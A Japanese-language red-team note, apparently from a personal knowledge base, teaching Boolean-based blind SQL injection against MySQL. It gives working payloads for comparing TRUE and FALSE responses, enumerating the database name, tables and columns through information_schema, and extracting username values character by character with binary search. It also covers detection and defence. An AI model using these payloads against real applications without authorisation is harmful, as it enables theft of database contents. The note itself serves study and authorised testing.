---
tags: [RedTeam, WebSecurity, SQLInjection, BlindSQLi]
aliases: [Boolean-Based Blind SQLi, Boolean SQL Injection]
---
# Boolean-Based Blind SQL Injection

## 1. 概要

Boolean-Based Blind SQL Injectionは、SQLの条件式が真（TRUE）か偽（FALSE）かによってアプリケーションの応答が変化することを利用し、データベース内の情報を推測する手法。

SQLエラーや検索結果そのものが表示されない場合にも成立する可能性がある。

攻撃者は、真偽が異なる条件を繰り返し入力し、応答差からデータベース内の情報を1文字ずつ推測する。

## 2. 攻撃原理

例えば、元のSQLが次の構造であるとする。

```sql
SELECT id, username
FROM users
WHERE username = '入力値'
```

入力値にSQLを注入できる場合、条件式の真偽によって検索結果が変化する。

```sql
' AND 1=1 -- -
```

```sql
' AND 1=2 -- -
```

前者はTRUE、後者はFALSEとなる。

元の条件が成立している場合、TRUE条件では通常の検索結果が返り、FALSE条件では検索結果が返らなくなる可能性がある。

ただし、実際の応答はアプリケーションの処理によって変化する。TRUEとFALSEのどちらが通常応答に対応するかは、検証によって判断する必要がある。

## 3. 成立条件

- SQL Injectionが成立している
- 入力がSQLの条件式に影響する
- TRUE/FALSEで応答に観測可能な差が生じる
- 応答差がキャッシュや負荷などのノイズに埋もれない
- 推測対象の情報を参照できる権限がある

## 4. 検証手順

### 4.1 正常なリクエストを記録する

入力値を変更せずにリクエストを送信し、正常時の応答を記録する。

確認する項目：

- HTTPステータスコード
- レスポンス本文
- レスポンス長
- HTML内の表示要素
- 検索結果の件数
- 応答時間

### 4.2 TRUE/FALSE条件を比較する

TRUE条件：

```sql
' AND 1=1 -- -
```

FALSE条件：

```sql
' AND 1=2 -- -
```

MySQLでは、`--`によるコメントアウトには後続の空白文字が必要となるため、例では`-- -`を使用している。

上記は文字列リテラル内への注入を想定した例である。数値型の入力位置では、先頭のシングルクォートは不要となる。

### 4.3 応答差を特定する

| 観測 | 解釈 |
|---|---|
| TRUEで通常応答、FALSEで結果が消える | 真偽条件による応答差がある可能性 |
| TRUE/FALSEで応答が変わらない | 入力がSQLに到達していない、または差が隠蔽されている可能性 |
| ステータスは同じで本文長が異なる | 本文の一部が条件に依存している可能性 |
| 実行ごとに応答が変わる | 動的コンテンツ、負荷、キャッシュ等のノイズの可能性 |

複数回実行し、応答差の再現性を確認する。

### 4.4 情報を推測する

応答差が確認できたら、推測対象を条件式に組み込む。

例えば、現在のデータベース名の1文字目が`a`であるかを確認する。

```sql
' AND SUBSTRING(DATABASE(),1,1)='a' -- -
```

TRUE/FALSEの応答差を確認することで、条件が成立したかを推測できる。

## 5. 情報探索の手順

以下はMySQLを対象としたペイロード例。

前提として、入力位置は文字列リテラル内であり、元のSELECTの条件式に対して注入できるものとする。

### 5.1 現在のデータベース名を推測する

現在のデータベース名を取得するには、`DATABASE()`を利用する。

まず、データベース名の長さを確認する。

```sql
' AND LENGTH(DATABASE())=8 -- -
```

上記はデータベース名が8文字であるかを確認する例。

次に、1文字目を確認する。

```sql
' AND SUBSTRING(DATABASE(),1,1)='a' -- -
```

2文字目を確認する。

```sql
' AND SUBSTRING(DATABASE(),2,1)='b' -- -
```

同様に位置と文字を変えながら、データベース名を推測する。

### 5.2 テーブル名を推測する

`information_schema.tables`を利用して、現在のデータベース内に存在するテーブル名を推測する。

まず、テーブルが存在するかを確認する。

```sql
' AND EXISTS(
    SELECT 1
    FROM information_schema.tables
    WHERE table_schema=DATABASE()
    AND table_name='users'
) -- -
```

TRUEであれば、`users`というテーブルが存在する可能性がある。

テーブル名が不明な場合は、`table_name`の文字列長や各文字を条件式に組み込んで推測する。

### 5.3 カラム名を推測する

`information_schema.columns`を利用して、対象テーブルのカラム名を推測する。

```sql
' AND EXISTS(
    SELECT 1
    FROM information_schema.columns
    WHERE table_schema=DATABASE()
    AND table_name='users'
    AND column_name='username'
) -- -
```

TRUEであれば、`users`テーブルに`username`というカラムが存在する可能性がある。

### 5.4 カラムのデータ型を推測する

同じく`information_schema.columns`を利用する。

```sql
' AND EXISTS(
    SELECT 1
    FROM information_schema.columns
    WHERE table_schema=DATABASE()
    AND table_name='users'
    AND column_name='username'
    AND data_type='varchar'
) -- -
```

TRUEであれば、対象カラムのデータ型が`varchar`である可能性がある。

### 5.5 対象カラムの値を推測する

対象テーブルとカラムが判明した場合、値を条件式に組み込んで推測できる。

例えば、`users`テーブルの`username`カラムの1件目の値の長さを確認する。

```sql
' AND LENGTH(
    (SELECT username FROM users LIMIT 0,1)
)=5 -- -
```

次に、1文字目を確認する。

```sql
' AND SUBSTRING(
    (SELECT username FROM users LIMIT 0,1),1,1
)='a' -- -
```

同様に文字位置を変えながら推測する。

## 6. 効率的な文字列推測

1文字ずつ候補を総当たりする方法は、文字数が増えるほどリクエスト数が増加する。

文字コードを利用した二分探索によって、候補を効率的に絞り込める。

例えば、1文字目の文字コードが`97`より大きいかを確認する。

```sql
' AND ASCII(SUBSTRING(DATABASE(),1,1))>97 -- -
```

TRUEであれば文字コードは97より大きく、FALSEであれば97以下である。

このように範囲を半分ずつ絞り込み、最終的に文字コードを特定する。

MySQLでは`ASCII()`を利用できるが、文字コードの扱いはDBMSや文字セットによって異なる。

## 7. 実行結果の読み方

| 観測 | 解釈 |
|---|---|
| TRUE条件で通常応答、FALSE条件で異なる応答 | 真偽に応じた差がある可能性 |
| 両方同じ応答 | 差が隠蔽されている、注入が成立していない等 |
| 実行ごとに結果が変わる | 動的コンテンツ、負荷、キャッシュ等のノイズ |
| ステータスは同じで本文長だけ異なる | 応答本文の一部が条件に依存している可能性 |
| 推測した文字列が途中で矛盾する | 文字位置、文字コード、文字列長、対象行の指定などを再確認する |

## 8. DBMS・環境による違い

| DBMS | 文字列・メタデータ参照の例 |
|---|---|
| MySQL | `SUBSTRING()`、`ASCII()`、`information_schema` |
| PostgreSQL | `SUBSTRING()`、`ASCII()`、`information_schema` |
| Microsoft SQL Server | `SUBSTRING()`、`ASCII()`、`INFORMATION_SCHEMA` |
| Oracle | `SUBSTR()`、`ASCII()`、`ALL_TABLES`、`ALL_TAB_COLUMNS` |
| SQLite | `SUBSTR()`、`UNICODE()`、`sqlite_master` |

文字列比較、文字コード、NULLの扱い、型変換、メタデータの参照権限などはDBMSによって異なる。

詳細は`02_DBMS/`配下を参照。

## 9. 検知と防御

- パラメータ化クエリを使用する
- 同一パラメータに対する大量の微小な条件変更を監視する
- 応答差だけで情報を推測されないよう、エラー・応答処理を適切に設計する
- DB監査ログとWebアクセスログを相関分析する
- DBアカウントの参照権限を必要最小限にする

## 10. 失敗時の確認

- 応答差が本当に入力条件に起因するか
- 動的広告・時刻・トークン等が本文差を生んでいないか
- キャッシュやロードバランサの影響
- WAFによる遮断や正規化
- 入力値がSQLクエリに到達しているか
- 元のSQL文の条件式と注入位置
- DBMSの種類と文字列関数の違い
- メタデータ参照権限の有無

## 11. 関連ページ

- [[Union_Based_SQLi|Union-Based SQLi]]
- [[Time_Based_SQLi|Time-Based SQLi]]
- [[Error_Based_SQLi|Error-Based SQLi]]
- [[Out_of_Band_SQLi|Out-of-Band SQLi]]
- [[03_RedTeam/05_InitialAccess/2_WebAttacks/SQLi/index|SQL Injection]]

## 12. 参考資料

- https://portswigger.net/web-security/sql-injection/blind
- https://owasp.org/www-community/attacks/Blind_SQL_Injection